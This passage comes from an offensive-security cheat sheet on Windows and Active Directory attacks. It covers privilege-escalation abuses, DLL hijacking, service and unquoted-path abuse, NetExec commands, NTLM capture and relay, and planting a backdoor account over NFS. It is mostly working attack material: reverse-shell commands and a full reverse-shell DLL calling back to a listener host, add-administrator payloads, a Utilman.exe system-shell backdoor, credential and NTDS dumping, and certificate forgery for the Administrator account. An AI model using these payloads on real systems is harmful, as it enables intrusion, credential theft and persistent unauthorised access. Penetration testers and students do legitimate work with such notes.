python -c "password = '<PASSWORD>'; import hashlib; print(hashlib.new('md4', password.encode('utf-16le')).hexdigest())"
```

```shell
python3 krbrelayx.py -hashes :7dfa0531d73101ca080c7379a9bff1c7 --target <RHOST>
```

```shell
python3 PetitPotam.py -u '<MACHINE_ACCOUNT>$' -p '<PASSWORD>' <RHOST> <RHOST>
```

or

```shell
python3 printerbug.py -hashes :7dfa0531d73101ca080c7379a9bff1c7 <DOMAIN>/'<MACHINE_ACCOUNT>$'@<RHOST> <RHOST>
```

or

```shell
netexec smb <RHOST> -u '<MACHINE_ACCOUNT>$' -p '<PASSWORD>' -M coerce_plus 
```

```shell
netexec smb <RHOST> -u '<MACHINE_ACCOUNT>$' -p '<PASSWORD>' -M coerce_plus -o LISTENER=<RHOST> METHOD=PrinterBug
```

```shell
export KRB5CCNAME=<FILE>.ccache
```

```shell
impacket-secretsdump -k <RHOST> -just-dc-ntlm
```

###### SeLoadDriverPrivilege

```cmd
sc.exe query
$services=(get-service).name | foreach {(Get-ServiceAcl $_)  | where {$_.access.IdentityReference -match 'Server Operators'}}
```

```cmd
sc.exe config VSS binpath="C:\temp\nc64.exe -e cmd <LHOST> <LPORT>"
sc.exe stop VSS
sc.exe start VSS
```

###### SeManageVolumePrivilege

> https://github.com/CsEnox/SeManageVolumeExploit

###### Grant full Permission on C:\ Drive

```cmd
.\SeManageVolumeExploit
```

###### Overwriting "Printconfig.dll" for SYSTEM Shell Access

1. Generate a custom DLL and locate it at `C:\Windows\System32\spool\drivers\x64\3\Printconfig.dll`.
2. Initiate the `PrintNotify` object by executing the following PowerShell commands:

```cmd
$type = [Type]::GetTypeFromCLSID("{854A20FB-2D44-457D-992F-EF13785D2B51}")
```

```cmd
$object = [Activator]::CreateInstance($type)
```

3. Attain a system shell access.

###### Golden Ticket

```cmd
.\SeManageVolumeExploit 
```

```cmd
certutil -store My
```

```cmd
certutil -exportPFX My 75b2f4bbd71f108945247b466161bdph <FILE>.pfx
```

```shell
certipy-ad forge -ca-pfx '<FILE>.pfx' -upn 'Administrator@<DOMAIN>' -subject 'CN=Administrator,CN=Users,DC=<DOMAIN>,DC=<DOMAIN>'
```

```shell
certipy-ad auth -pfx administrator_forged.pfx -dc-ip <RHOST>
```

###### SeTakeOwnershipPrivilege

```cmd
takeown /f C:\Windows\System32\Utilman.exe
```

```cmd
icacls C:\Windows\System32\Utilman.exe /grant Everyone:F
```

```cmd
C:\Windows\System32\> copy cmd.exe utilman.exe
```

Click the `Ease of Access` button on the logon screen to get a shell with `NT Authority\System` privileges.

###### SeImpersonate and SeAssignPrimaryToken Privilege

> https://github.com/antonioCoco/RogueWinRM

```cmd
.\RogueWinRM.exe -p "C:\> .\nc64.exe" -a "-e cmd.exe <LHOST> <LPORT>"
```

##### DLL Hijacking

###### Standard Search Order

1. The directory from which the application loaded.
2. The system directory.
3. The 16-bit system directory.
4. The Windows directory. 
5. The current directory.
6. The directories that are listed in the PATH environment variable.

```cmd
Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}
icacls .\PATH\TO\BINARY\<BINARY>.exe
Restart-Service <SERVICE>
$env:path
```

###### DLL Abuse

###### customdll.cpp

###### Example 1

```cpp
#include <stdlib.h>
#include <windows.h>

BOOL APIENTRY DllMain(
HANDLE hModule,// Handle to DLL module
DWORD ul_reason_for_call,// Reason for calling function
LPVOID lpReserved ) // Reserved
{
    switch ( ul_reason_for_call )
    {
        case DLL_PROCESS_ATTACH: // A process is loading the DLL.
        int i;
        i = system ("net user <USERNAME> <PASSWORD> /add");
        i = system ("net localgroup administrators <USERNAME> /add");
        break;
        case DLL_THREAD_ATTACH: // A process is creating a new thread.
        break;
        case DLL_THREAD_DETACH: // A thread exits normally.
        break;
        case DLL_PROCESS_DETACH: // A process unloads the DLL.
        break;
    }
    return TRUE;
}
```

###### Compiling customdll.cpp

```shell
x86_64-w64-mingw32-gcc customdll.cpp --shared -o customdll.dll
```

Copy the `.dll` file to the desired path.

```cmd
Restart-Service <SERVICE>
Get-LocalGroupMember administrators
```

###### Example 2

```cpp
#include <winsock2.h>
#include <windows.h>
#include <stdio.h>
#pragma comment(lib,"ws2_32")

extern "C" __declspec(dllexport) void OptionalFunction()
{
    WSADATA wsaData;
    SOCKET Winsock;
    struct sockaddr_in hax;
    char ip_addr[16] = "<LHOST>";
    char port[6] = "<LPORT>";
    STARTUPINFO ini_processo;
    PROCESS_INFORMATION processo_info;

    WSAStartup(MAKEWORD(2, 2), &wsaData);
    Winsock = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);

    struct hostent *host;
    host = gethostbyname(ip_addr);
    strcpy_s(ip_addr, 16, inet_ntoa(*((struct in_addr *)host->h_addr)));

    hax.sin_family = AF_INET;
    hax.sin_port = htons(atoi(port));
    hax.sin_addr.s_addr = inet_addr(ip_addr);

    WSAConnect(Winsock, (SOCKADDR*)&hax, sizeof(hax), NULL, NULL, NULL, NULL);

    memset(&ini_processo, 0, sizeof(ini_processo));
    ini_processo.cb = sizeof(ini_processo);
    ini_processo.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    ini_processo.hStdInput = ini_processo.hStdOutput = ini_processo.hStdError = (HANDLE)Winsock;

    TCHAR cmd[255] = TEXT("cmd.exe");
    CreateProcess(NULL, cmd, NULL, NULL, TRUE, 0, NULL, NULL, &ini_processo, &processo_info);
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
        // If the service only loads the DLL without explicitly calling OptionalFunction,
        // uncomment the next line to fire the shell as soon as the DLL is mapped:
        // OptionalFunction();
        break;
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

###### Compiling customdll.cpp

```shell
x86_64-w64-mingw32-gcc -shared -o customdll.dll customdll.cpp -lws2_32
i686-w64-mingw32-gcc -shared -o customdll.dll customdll.cpp -lws2_32
```

##### Leveraging Windows Services

###### Running Services Enumeration

```cmd
Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}
```

###### Service Configuration Enumeration

```cmd
Get-CimInstance -ClassName win32_service | Select Name, StartMode | Where-Object {$_.Name -like '<SERVICE>'}
```

###### Permission Table

| Mask | Permissions |
| --- | --- |
| F | Full access |
| M | Modify access |
| RX | Read and execute access |
| R | Read-only access |
| W | Write-only access |

###### Permission Enumeration

```cmd
icacls "C:\PATH\TO\BINARY\<BINARY>"
```

###### Permissions Abuse

###### adduser.c

```c
#include <stdlib.h>

int main ()
{
  int i;
  
  i = system ("net user <USERNAME> <PASSWORD> /add");
  i = system ("net localgroup administrators <USERNAME> /add");
  
  return 0;
}
```

###### Compiling

```shell
x86_64-w64-mingw32-gcc adduser.c -o adduser.exe
```

###### Execution

```cmd
net stop <SERVICE>
net start <SERVICE>
```

or 

```cmd
shutdown /r /t 0
Get-LocalGroupMember administrators
```

###### PowerView Example

```cmd
powershell -ep bypass
. .\PowerUp.ps1
Get-ModifiableServiceFile
Install-ServiceBinary -Name '<SERVICE>'
```

###### Service Execution Properties Enumeration

```cmd
$ModifiableFiles = echo 'C:\PATH\TO\BINARY\<BINARY>.exe' | Get-ModifiablePath -Literal
$ModifiableFiles
$ModifiableFiles = echo 'C:\PATH\TO\BINARY\<BINARY>.exe argument' | Get-ModifiablePath -Literal
$ModifiableFiles
$ModifiableFiles = echo 'C:\PATH\TO\BINARY\<BINARY>.exe argument -conf=C:\temp\path' | Get-ModifiablePath -Literal
$ModifiableFiles
```

##### Unquoted Service Paths

###### Search Order

```shell
C:\example.exe
C:\Program Files\example.exe
C:\Program Files\my example\example.exe
C:\Program Files\my example\my example\example.exe
```

###### Service Path Enumeration

Place a `.exe` file in the desired folder, then `start` or `restart` the `service`.

```cmd
Get-CimInstance -ClassName win32_service | Select Name,State,PathName
wmic service get name,pathname |  findstr /i /v "C:\Windows\\" | findstr /i /v """
Start-Service <SERVICE>
Stop-Service <SERVICE>
icacls "C:\"
icacls "C:\Program Files"
icacls "C:\Program Files\my example"
Start-Service <SERVICE>
Get-LocalGroupMember administrators
```

###### PowerView Example

```cmd
powershell -ep bypass
. .\PowerUp.ps1
Get-UnquotedService
Write-ServiceBinary -Name '<SERVICE>' -Path "C:\Program Files\my example\example.exe"
Start-Service <SERVICE>
Get-LocalGroupMember administrators
```

##### Scheduled Tasks Enumeration

Place a `.exe` file in the desired folder and wait for the `scheduled task` to get `executed`.

```cmd
schtasks /query /fo LIST /v
icacls C:\PATH\TO\BINARY\<BINARY>.exe
Get-LocalGroupMember administrators
```

##### writeDACL

> https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/

```cmd
$SecPassword = ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('<DOMAIN>\<USERNAME>', $SecPassword)
Add-ObjectACL -PrincipalIdentity <USERNAME> -Credential $Cred -Rights DCSync
```

#### NetExec

> https://github.com/Pennyw0rth/NetExec

> https://www.netexec.wiki/

##### Modules

```shell
netexec smb -L
netexec ldap -L
netexec winrm -L
netexec mssql -L
netexec ssh -L
netexec ftp -L
netexec rdp -L
netexec wmi -L
netexec nfs -L
netexec vnc -L
```

##### Authentication

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>'
netexec smb <RHOST> -u '<USERNAME>' -H '<HASH>'
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>'
netexec ldap <RHOST> -u '<USERNAME>' -H '<HASH>'
netexec winrm <RHOST> -u '<USERNAME>' -p '<PASSWORD>'
netexec winrm -u /t -p '<PASSWORD>' -d '<DOMAIN>' <RHOST>
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>'
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN>
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --port <RPORT>
netexec wmi <RHOST> -u '<USERNAME>' -p '<PASSWORD>'
netexec wmi <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN>
netexec wmi <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth
```

###### Null Session

```shell
netexec smb <RHOST> -u '' -p ''
netexec smb <RHOST> -u ' ' -p ' '
```

###### Guest Account

```shell
netexec smb <RHOST> -u 'Guest' -p ''
```

###### Local Authenitcation

```shell
netexec smb <RHOST> -u '<USERNAME>' --local-auth
```

###### Kerberos

###### Kerberos Authentication

```shell
netexec smb <RHOST> -u '<USERNAME>' --use-kcache
```

###### Generate TGT

```shell
netexec smb <RHOST> -u <USERNAME> -p <PASSWORD> --generate-tgt /PATH/TO/FILE/<FILE>.ccache
export KRB5CCNAME=<FILE>.ccache
netexec smb <RHOST> -u <USERNAME> -k --use-kcache
```

###### Generate krb5.conf

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --generate-krb5-file ./krb5.conf
export KRB5_CONFIG=./krb5.conf
echo '<PASSWORD>' | kinit <USERNAME>@<DOMAIN>
klist
```

##### Password Spraying

```shell
netexec <PROTOCOL> <RHOST> -u <USERNAME> <USERNAME> <USERNAME> -p <PASSWORD>
netexec <PROTOCOL> <RHOST> -u <USERNAME> <USERNAME> <USERNAME> -p <PASSWORD> --ignore-pw-decoding
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --continue-on-success
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --no-bruteforce
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --no-bruteforce --continue-on-success
```

##### SMB Protocol

###### SMB Share Enumeration

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>'  --shares
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>'  --shares --dir
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>'  --shares --dir "<FOLDER>"
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>'  --shares --smb-timeout 10
```

###### Download Files

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares -M spider_plus
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares -M spider_plus -o READ_ONLY=false
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares -M spider_plus -o DOWNLOAD_FLAG=true
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares -M spider_plus -o DOWNLOAD_FLAG=true MAX_FILE_SIZE=99999999
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --share <SHARE> --get-file <FILE> <FILE>
```

###### File Handling

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --get-file \\PATH\\TO\FOLDER\\<FILE> /PATH/TO/FOLDER/<FILE> 
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --put-file /PATH/TO/FILE/<FILE> \\PATH\\TO\FOLDER\\<FILE>
```

###### RID Brute Force

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares --rid-brute
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares --rid-brute 100000
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares --rid-brute | grep 'SidTypeUser' | awk '{print $6}'
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares --rid-brute | grep 'SidTypeUser' | awk '{print $6}'  | awk -F '\\' '{print $2}'
```

###### Vulnerability Scanning

```shell
netexec smb <RHOST> -u '' -p '' -M ms17-010
netexec smb <RHOST> -u '' -p '' -M smbghost
netexec smb <RHOST> -u '' -p '' -M zerologon
netexec smb <RHOST> -u '' -p '' -M badsuccessor
netexec smb <RHOST> -u '' -p '' -M printnightmare
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M nopac
netexec smb <RHOST> -u '' -p '' -M coerce_plus
netexec smb <RHOST> -u '' -p '' -M coerce_plus -o LISTENER=<LHOST>
netexec smb <RHOST> -u '' -p '' -M coerce_plus -o LISTENER=<LHOST> ALWAYS=true
netexec smb <RHOST> -u '' -p '' -M coerce_plus -o METHOD=PetitPotam
```

###### System Enumeration

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --users
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --users-export <FILE>
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --groups
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-group
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --pass-pol
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --disks
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --smb-sessions
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --loggedon-users
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M powershell_history
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M bitlocker
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M enum_av
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M spooler
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M webdav
```

###### Credentials Dumping

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --sam
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --lsa
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dpapi
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dpapi cookies
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dpapi nosystem
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth --dpapi nosystem
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --ntds
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M eventlog_creds
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_autologin
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_password
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M lsassy
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M nanodump
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M ntdsutil
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M backup_operator
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M putty
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M vnc
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M mremoteng
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M notepad
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M notepad++
```

###### Timeroasting

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M timeroast
```

###### User Handling

###### Change User Password

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M change-password -o NEWPASS=<PASSWORD>
```

###### Change Password of a different User

```shell
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M change-password -o USER=<USERNAME> NEWPASS=<PASSWORD>
```

###### Command Execution

```shell
netexec smb <RHOST> -u '<USERNAME>' -H '<HASH>' -x <COMMAND>
netexec smb <RHOST> -u '<USERNAME>' -M pi -o PID=<PID> EXEC=<COMMAND>
```

##### LDAP

###### Domain Enumeration

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --users
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --users-export <FILE>
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --active-users
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --groups
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --groups "<GROUP>"
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --admin-count
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --query "(adminCount=1)" "sAMAccountName"
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dc-list
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --find-delegation
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M get-desc-users
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M adcs
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M pre2k
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M maq
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M enum_trusts
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M ldap-checker
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M whoami
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M sccm -o REC_RESOLVE=TRUE
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound -ns <RHOST> -c All
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound --dns-tcp --dns-server <RHOST> -c All
```

###### Find Domain SID

```shell
netexec ldap <RHOST> -u '<USERNAME>' -k --get-sid
```

###### Forest Trust Enumeration

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> --query '(&(objectClass=trustedDomain)(trustPartner=<DOMAIN>))' 'distinguishedName trustPartner trustDirection trustType trustAttributes securityIdentifier'
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> --query '(&(objectClass=trustedDomain)(trustPartner=<DOMAIN>))' 'distinguishedName trustPartner trustDirection trustType trustAttributes securityIdentifier'
```

```python
python3 -c 'v=72; print(f"{v} = {v:#x}"); print([name for bit,name in [(0x1,"NON_TRANSITIVE"),(0x2,"UPLEVEL_ONLY"),(0x4,"QUARANTINED"),(0x8,"FOREST_TRANSITIVE"),(0x10,"CROSS_ORGANIZATION"),(0x20,"WITHIN_FOREST"),(0x40,"TREAT_AS_EXTERNAL"),(0x400,"PIM_TRUST")] if v & bit])'
```

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> --query '(&(objectClass=group)(objectSid=*))' 'sAMAccountName objectSid memberOf'
```

###### LDAP Queries

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --query '(sAMAccountName=Administrator)' ''
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --query '(sAMAccountName=Administrator)' 'sAMAccountName objectClass pwdLastSet'
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dns-server <RHOST> --query '(&(objectClass=organizationalUnit)(ou=<OU>))' 'distinguishedName objectGUID'
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dns-server <RHOST> --query '(sAMAccountName=<GROUP>)' 'distinguishedName objectSid member'
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dns-server <RHOST> --query '(sAMAccountName=<USERNAME>)' 'distinguishedName objectSid memberOf'
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M daclread -o TARGET_DN='OU=<OU>,DC=<DOMAIN>,DC=<DOMAIN>' ACTION=read PRINCIPAL=<GROUP>
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M daclread -o TARGET_DN='OU=<OU>,DC=<DOMAIN>,DC=<DOMAIN>' ACTION=read PRINCIPAL=<USERNAME>
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --query '(&(objectClass=user)(sAMAccountName=<USERNAME>))' 'distinguishedName sAMAccountName userPrincipalName userAccountControl pwdLastSet'
```

###### Domain Access Control List (DACL) Enumeration

```shell
netexec ldap -k --kdcHost <RHOST> -M daclread -o TARGET=Administrator ACTION=read
netexec ldap -k --kdcHost <RHOST> -M daclread -o TARGET=Administrator ACTION=read PRINCIPAL=<USERNAME>
netexec ldap -k --kdcHost <RHOST> -M daclread -M daclread -o TARGET_DN="DC=<DOMAIN>,DC=<DOMAIN>" ACTION=read RIGHTS=DCSync
netexec ldap -k --kdcHost <RHOST> -M daclread -M daclread -o TARGET=Administrator ACTION=read ACE_TYPE=denied
netexec ldap -k --kdcHost <RHOST> -M daclread -M daclread -o TARGET=../../<FILE> ACTION=backup
```

###### Credentials Dumping

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --gmsa
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --gmsa -k
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --gmsa-convert-id <ID>
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --gmsa-decrypt-lsa <ACCOUNT>
```

###### ASREPRoast

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '' --asreproast hashes.asreproast
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --asreproast hashes.asreproast
netexec ldap <RHOST> -u '<USERNAME>' -p '' --asreproast hashes.asreproast --kdcHost <DOMAIN>
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --asreproast hashes.asreproast --kdcHost <DOMAIN>
```

###### Kerberoasting

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --kerberoasting hashes.kerberoasting
```

###### Delegation

###### Find Delegation

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --find-delegation
```

###### Find Unconstrained Delegation

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --trusted-for-delegation
```

###### Active Directory Certificate Services (AD CS)

###### ESC8: NTLM Relay to AD CS HTTP Endpoints

```shell
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M adcs
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M adcs -o SERVER=<RHOST>
```

##### WinRM

###### Command Execution

```shell
netexec winrm <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -X <COMMAND>
```

##### MSSQL

###### RID Brute Force

```shell
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --rid-brute
```

###### Privilege Escalation

```shell
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M mssql_priv
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M mssql_priv -o ACTION=privesc
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M mssql_priv -o ACTION=rollback
```

###### Command Execution

```shell
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth -x whoami
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth -q 'SELECT name FROM master.dbo.sysdatabases;'
```

###### File Handling

```shell
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --get-file \\PATH\\TO\FOLDER\\<FILE> /PATH/TO/FOLDER/<FILE>
netexec mssql <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --put-file /PATH/TO/FILE/<FILE> \\PATH\\TO\FOLDER\\<FILE>
```

##### SSH

###### Command Execution

```shell
netexec ssh <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -x <COMMAND>
```

###### File Handling

```shell
netexec ssh <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --get-file /PATH/TO/FOLDER/<FILE> <FILE>
netexec ssh <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --put-file <FILE> /PATH/TO/FOLDER/<FILE>
```

##### FTP

###### File Handling

```shell
netexec ftp <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --ls
netexec ftp <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --get-file <FILE>
netexec ftp <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --put-file <FILE> <FILE>
```

##### RDP

###### Take Screenshot

```shell
netexec rdp <RHOST> --nla-screenshot
netexec rdp <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --screenshot --screentime 3
```

##### WMI

###### Command Execution

```shell
netexec wmi <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -x <COMMAND>
```

##### NFS

###### Share Enumeration

```shell
netexec nfs <RHOST>
netexec nfs <RHOST> --shares
netexec nfs <RHOST> --enum-shares
netexec nfs <RHOST> --share '/var/nfs/general' --ls '/'
```

####### File Handling

```shell
netexec nfs <RHOST> --get-file /PATH/TO/FOLDER/<FILE> <FILE>
netexec nfs <RHOST> --put-file <FILE> /PATH/TO/FOLDER/<FILE>
```

###### Escape to root File System

| Username | Password |
| --- | --- |
| backdoor | P@ssword123! |

```shell
netexec nfs <RHOST> --ls '/'
netexec nfs <RHOST> --get-file '/etc/shadow' etc_shadow
netexec nfs <RHOST> --get-file '/etc/passwd' etc_passwd
echo 'backdoor$6$QF0YMBn9$Gj7DTxYtq7ie3zTOSSHrFsp2DpWqTpV0xunqkGxU7UlK8tZkW6zzFNRy8GwsVqYFxflK0zPbAAKQt6VwAhWqsyO:18000:0:99999:7:::' >> etc_shadow
echo 'backdoor:x:1003:1001:,,,:/home/backdoor:/bin/bash' >> etc_passwd
netexec nfs <RHOST> --put-file etc_shadow '/etc/shadow'
netexec nfs <RHOST> --put-file etc_passwd '/etc/passwd'
ssh backdoor@<RHOST>
```

#### NTLM

##### NTLM Hash Conversion

```python
python3 -c 'import hashlib; print(hashlib.new("md4","P@ssw0rd123".encode("utf-16le")).hexdigest())'
```

##### Unauthenticated

###### LLMNR/mDNS/NBNS Poisoning

###### Capture

```shell
sudo responder -I eth0
sudo responder -I eth0 -A
sudo responder -I eth0 -W
```

###### Relay

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
python ntlmrelayx.py -6 -smb2support -t <RHOST>
```

###### DHCPv6 Spoofing

###### Capture

```shell
sudo responder -I eth0 -A
mitm6 -d <DOMAIN> -hb <LHOST>
```

###### Relay

```shell
mitm6 -d <DOMAIN> -hb <LHOST>
python ntlmrelayx.py -6 -smb2support -t <RHOST>
```

###### PetitPotam

###### Capture

```shell
sudo responder -I eth0 -A
python PetitPotam.py <LHOST> <RHOST>
```

or

```shell
sudo responder -I eth0 -A
netexec smb <RHOST> -M coerce_plus -M Petitpotam -L <LHOST>
```

###### Relay

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
python PetitPotam.py <LHOST> <RHOST>
```

or

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
netexec smb <RHOST> -M coerce_plus -M Petitpotam -L <LHOST>
```

##### Authenticated

###### PetitPotam

###### Capture

```shell
sudo responder -I eth0 -A
python PetitPotam.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' <LHOST> <RHOST>
```

or

```shell
sudo responder -I eth0 -A
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M Petitpotam -L <LHOST>
```

###### Relay

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
python PetitPotam.py -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' <LHOST> <RHOST>
```

or

```shell
python ntlmrelayx.py -smb2support -t <RHOST>
netexec smb <RHOST> -u <USERNAME> -p '<PASSWORD>' -M coerce_plus -M Petitpotam -L <LHOST>
```

###### DFSCoerce

###### Capture

```shell
